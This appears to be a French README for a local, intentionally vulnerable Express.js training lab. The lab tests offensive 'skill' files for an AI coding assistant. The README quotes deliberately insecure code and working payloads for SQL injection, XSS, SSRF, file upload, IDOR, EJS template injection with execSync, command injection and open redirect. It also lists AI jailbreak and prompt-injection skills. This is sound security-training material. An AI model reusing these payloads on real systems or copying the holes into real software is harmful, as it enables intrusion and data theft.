# claudeRed — Point de situation

## C'est quoi ce projet ?

Deux choses distinctes dans ce dossier :

### 1. Claude-Red (le repo cloné)
`/Users/josseaume/Desktop/Claude-Red/`

Une bibliothèque de **58 fichiers SKILL.md** pour Claude Code, créée par SnailSploit.
Chaque fichier est une méthodologie offensive complète sur une surface d'attaque précise.

Comment ça marche : quand tu parles à Claude de "SQLi" ou "XSS", il détecte le contexte et charge le fichier SKILL.md correspondant → il se comporte alors comme un opérateur red team spécialisé sur ce sujet, avec les outils, les payloads, les techniques d'escalade, etc.

Usage prévu : red team autorisé, bug bounty, CTF, formation sécurité.

### 2. Le lab vulnérable (ce projet)
`/Users/josseaume/Desktop/claudeRed/` ← tu es ici

Un serveur Express.js avec des pages **intentionnellement vulnérables** pour tester les skills Claude-Red.
Lance avec : `npm start` → `http://localhost:3000`

---

## Les skills disponibles dans Claude-Red

### Web Application (16 skills)
| Skill | Surface d'attaque |
|---|---|
| offensive-sqli | SQL Injection — error/blind/OOB, UNION, WAF bypass |
| offensive-xss | XSS — reflected, stored, DOM, mutation, CSP bypass |
| offensive-ssrf | SSRF — cloud metadata, bypass de filtre |
| offensive-ssti | SSTI — détection moteur, chemins vers RCE |
| offensive-xxe | XXE — OOB exfil, blind exploitation |
| offensive-idor | IDOR — énumération, logique métier |
| offensive-file-upload | Upload — bypass extension, polyglots, webshells |
| offensive-rce | RCE — command injection, chainage |
| offensive-deserialization | Désérialisation — Java/PHP/.NET gadget chains |
| offensive-race-condition | Race conditions — TOCTOU, single-packet |
| offensive-request-smuggling | HTTP smuggling — CL.TE, TE.CL, h2 desync |
| offensive-open-redirect | Open redirect — OAuth abuse, pivot SSRF |
| offensive-parameter-pollution | HPP — bypass WAF, confusion logique |
| offensive-graphql | GraphQL — introspection, batching, IDOR |
| offensive-waf-bypass | WAF bypass — encodage, chunking, mutation |
| offensive-business-logic | Logique métier — workflow bypass, pricing |

### Autres catégories
- **Auth & Identity** : JWT (alg:none, key confusion), OAuth (token leakage, PKCE bypass)
- **Active Directory** : Kerberoast, ASREProast, ADCS ESC1-15, ACL abuse
- **Wireless** : WPA2/3, evil-twin, BLE, Zigbee, Z-Wave, LoRa (13 skills)
- **Cloud** : AWS/Azure/GCP privesc, IMDS, cross-account
- **Mobile** : Android + iOS, Frida, certificate pinning
- **IoT** : Hardware, firmware, RTOS, ICS/OT
- **Infrastructure** : EDR evasion, shellcode, C2, kill chain complet
- **Exploit Dev** : Stack/heap, ROP chains, mitigations (ASLR, CFG, CET)
- **Fuzzing** : AFL++, libFuzzer, bug identification
- **Recon** : OSINT, theHarvester, Maltego
- **AI Security** : Prompt injection, jailbreak, RAG poisoning

---

## Le lab vulnérable — Détail des challenges

### Démarrer le lab
```bash
cd /Users/josseaume/Desktop/claudeRed
npm start
# → http://localhost:3000
```

---

### Challenge 1 — SQL Injection
**URL** : `http://localhost:3000/sqli`
**Skill** : `offensive-sqli`

**La faille** : la requête SQL est construite par concaténation directe de l'input utilisateur, sans paramètre préparé.

```javascript
// Code vulnérable dans index.js
const sql = `SELECT id, username, email, role FROM users WHERE username = '${search}'`
```

**Payloads à tester** :
```
' OR 1=1 --                    → dump tous les utilisateurs
' OR '1'='1                    → bypass auth
' UNION SELECT 1,username,password,email,role FROM users --   → exfil passwords
```

**Flag** : `Flag{SQLi_admin_pwned}` (dans le champ password de l'admin)

---

### Challenge 2 — XSS Reflected + Stored
**URL** : `http://localhost:3000/xss`
**Skill** : `offensive-xss`

**La faille** : l'input utilisateur est injecté directement dans le HTML sans encodage.

```javascript
// Reflected : l'input est reflété sans échappement
const reflected = name ? `<div>Bonjour, ${name} !</div>` : '';

// Stored : stocké en DB et affiché sans sanitisation
db.run('INSERT INTO comments (author, content) VALUES (?, ?)', [author, content]);
// puis affiché : `<div>${c.content}</div>`
```

**Payloads à tester** :
```
Reflected : ?name=<script>alert(document.cookie)</script>
Stored    : poster <img src=x onerror=alert('XSS stored!')> dans les commentaires
SVG       : <svg/onload=alert(1)>
```

---

### Challenge 3 — SSRF
**URL** : `http://localhost:3000/ssrf`
**Skill** : `offensive-ssrf`

**La faille** : le serveur fetch toute URL fournie par l'utilisateur sans whitelist ni filtre d'adresse IP.

```javascript
// Aucune validation de l'URL
const mod = url.startsWith('https') ? https : http;
mod.get(url, (resp) => { ... });
```

**Cibles à atteindre** :
```
http://127.0.0.1:3000/admin        → endpoint admin protégé (flag !)
http://localhost:3000/api/internal → API interne (credentials DB)
```

**Flag** : `Flag{SSRF_internal_access_granted}` (visible uniquement depuis localhost)

---

### Challenge 4 — File Upload
**URL** : `http://localhost:3000/upload`
**Skill** : `offensive-file-upload`

**La faille** : multer accepte tout fichier, le nom original est conservé sans sanitisation.

```javascript
// Nom de fichier original non sanitisé → path traversal possible
filename: (req, file, cb) => cb(null, file.originalname)
```

**Techniques à tester** :
1. Uploader un `.html` avec XSS → ouvrir `/uploads/xss.html`
2. Uploader un `.svg` malveillant avec `<script>`
3. Renommer le fichier `../../package.json` avant upload (path traversal)

---

### Challenge 5 — IDOR
**URL** : `http://localhost:3000/idor`
**Skill** : `offensive-idor`

**La faille** : l'API retourne le profil de n'importe quel utilisateur par ID sans vérifier que c'est bien le bon utilisateur connecté.

```javascript
// Aucune vérification : req.query.id == session.userId
const user = queryOne('SELECT * FROM users WHERE id = ?', [id]);
res.json(user); // expose le password !
```

**Objectif** : `GET /api/profile?id=1` → accède au profil admin et récupère son password (flag).

---

### Challenge 6 — SSTI (EJS)
**URL** : `http://localhost:3000/ssti`
**Skill** : `offensive-ssti`

**La faille** : l'input utilisateur est rendu directement comme template EJS côté serveur, avec accès à `require` et `process`.

```javascript
// require et process passés au contexte du template !
const output = ejs.render(template, { user, require, process });
```

**Payloads à tester** :
```
<%= 7*7 %>                                              → détection (49)
<%= process.version %>                                  → version Node.js
<%= require('fs').readdirSync('.').toString() %>         → liste fichiers
<%= require('child_process').execSync('id').toString() %> → RCE !
```

---

### Challenge 7 — RCE / Command Injection
**URL** : `http://localhost:3000/rce`
**Skill** : `offensive-rce`

**La faille** : l'input est concaténé directement dans un appel `exec()`.

```javascript
// Injection directe dans le shell
exec(`ping -c 2 ${host}`, { timeout: 8000 }, callback);
```

**Payloads à tester** :
```
127.0.0.1; id
127.0.0.1 && whoami
127.0.0.1; ls -la
127.0.0.1; cat index.js
127.0.0.1; env
```

---

### Challenge 8 — Open Redirect
**URL** : `http://localhost:3000/redirect`
**Skill** : `offensive-open-redirect`

**La faille** : le paramètre `?url=` redirige vers n'importe quelle URL sans validation du domaine.

```javascript
// Redirection sans whitelist
return res.redirect(url);
```

**Cas d'usage offensif** :
- Phishing : lien légitime (`localhost:3000`) qui redirige vers un clone malveillant
- OAuth abuse : si ce paramètre est utilisé comme `redirect_uri`

**Bypasses de filtre** (si une whitelist "doit commencer par /" était en place) :
```
//evil.com         → protocol-relative URL
/\evil.com         → backslash trick
/%2Fevil.com       → URL encoding
```

---

## Utiliser les skills Claude-Red avec le lab

### Installation des skills
```bash
# Option 1 : tous les skills
cp -r /Users/josseaume/Desktop/Claude-Red/Skills ~/.claude/skills/

# Option 2 : une seule catégorie
cp -r /Users/josseaume/Desktop/Claude-Red/Skills/web ~/.claude/skills/

# Option 3 : utiliser le script d'installation
cd /Users/josseaume/Desktop/Claude-Red
./install.sh
```

### Workflow d'utilisation
1. Lancer le lab : `npm start` dans ce dossier
2. Ouvrir Claude Code dans ce dossier
3. Mentionner la surface d'attaque (ex: "teste SQLi sur http://localhost:3000/sqli")
4. Claude détecte le contexte, charge le skill correspondant, applique la méthodologie

### Exemple de session avec Claude
```
Toi : "Teste le endpoint SQLi sur http://localhost:3000/sqli?search="
→ Claude charge offensive-sqli
→ Il cartographie les vecteurs d'injection
→ Il teste les payloads en ordre (détection → enumération → exfiltration)
→ Il documente les findings
```

---

## Structure des fichiers

```
/Users/josseaume/Desktop/
├── Claude-Red/              ← repo SnailSploit cloné
│   ├── Skills/
│   │   ├── web/             ← 16 skills web
│   │   ├── auth/            ← JWT, OAuth
│   │   ├── active-directory/
│   │   ├── wireless/        ← 13 skills
│   │   ├── cloud/
│   │   ├── infrastructure/
│   │   ├── exploit-dev/
│   │   ├── fuzzing/
│   │   ├── recon/
│   │   ├── ai/
│   │   └── utility/
│   └── install.sh
│
└── claudeRed/               ← ce projet (lab vulnérable)
    ├── index.js             ← serveur Express avec tous les challenges
    ├── package.json
    ├── POINT.md             ← ce fichier
    └── uploads/             ← créé au premier upload
```

---

## Rappel sécurité

Ce lab tourne uniquement en local (`localhost:3000`).
Ne jamais l'exposer sur un réseau — il contient des vulnérabilités RCE réelles.
Stopper le serveur avec `Ctrl+C` quand tu n'utilises plus le lab.
